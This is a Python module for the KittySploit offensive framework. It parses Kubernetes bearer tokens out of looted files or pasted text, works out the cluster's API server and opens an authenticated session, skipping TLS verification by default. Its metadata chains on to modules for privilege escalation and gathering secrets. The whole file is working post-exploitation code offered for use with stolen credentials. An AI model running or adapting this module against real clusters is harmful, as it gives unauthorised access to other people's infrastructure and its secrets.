#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Open a Kubernetes API session from looted token or workflow variables."""

from __future__ import annotations

import json
from pathlib import Path

from kittysploit import *
from core.framework.base_module import ModuleResult
from lib.protocols.kubernetes.kube_token_bridge import KubeLootTokenBridge


class Module(Auxiliary):
    __info__ = {
        "name": "Kubernetes API BIND session launcher",
        "description": (
            "Parse kube JWT/bearer tokens and bind listeners/container/kubernetes_api "
            "for post/kubernetes modules."
        ),
        "author": "KittySploit Team",
        "tags": ["kubernetes", "k8s", "loot", "bind", "workflow"],
        "agent": {
            "produces": ["authenticated_session", "kubernetes_api"],
            "chain": {
                "suggested_followups": [
                    "post/kubernetes/analyze/token_privesc",
                    "post/kubernetes/gather/secrets",
                ],
            },
        },
    }

    target = OptString("", "API host or full https://host:6443", True)
    api_server = OptString("", "Override API server URL", False)
    token = OptString("", "Bearer token (skip loot parsing)", False)
    namespace = OptString("default", "Default namespace", False)
    insecure = OptBool(True, "Skip TLS verify", False)
    loot_path = OptString("", "Loot JSON/text path", False)
    inline_text = OptString("", "Raw YAML/text with token", False)
    port = OptPort(6443, "API port when building URL from host", False)

    def __init__(self, framework=None):
        super().__init__(framework)
        self.kubernetes_session_id = ""

    def run(self):
        bridge = KubeLootTokenBridge()
        host = str(self.target or "").strip()
        api = str(self.api_server or "").strip()
        tok = str(self.token or "").strip()
        inline = str(self.inline_text or "").strip()
        loot = str(self.loot_path or "").strip()

        blobs = [inline] if inline else []
        if loot:
            path = Path(loot)
            if not path.is_file() and self.framework:
                path = Path(getattr(self.framework, "output_dir", ".")) / loot.lstrip("/")
            payload = bridge.read_loot_file(path)
            if payload is not None:
                if isinstance(payload, str):
                    blobs.append(payload)
                else:
                    parsed_api, parsed_tok = bridge.parse_loot(payload)
                    api = api or parsed_api
                    tok = tok or parsed_tok
                    blobs.append(json.dumps(payload))

        if not tok:
            for blob in blobs:
                tokens = bridge.extract_tokens(blob)
                if tokens:
                    tok = tokens[0]
                    break

        if not api:
            default = host
            if default and not default.startswith("http"):
                default = f"https://{default}:{int(self.port or 6443)}"
            for blob in blobs + [host]:
                api = bridge.extract_api_server(blob, default_host=default)
                if api:
                    break
        if not api and host:
            api = host if "://" in host else f"https://{host}:{int(self.port or 6443)}"

        if not api or not tok:
            print_error("api_server and token are required (set explicitly or via loot/inline_text)")
            return False

        print_status(f"Binding Kubernetes API {api}")
        session_id = bridge.spawn_kubernetes_session(
            self.framework,
            api_server=api,
            token=tok,
            namespace=str(self.namespace or "default"),
            insecure=bool(self.insecure),
        )
        if not session_id:
            print_error("Kubernetes BIND failed")
            return False

        self.kubernetes_session_id = session_id
        print_success(f"Kubernetes session: {session_id}")
        return ModuleResult(success=True, session_id=session_id, data={"api_server": api})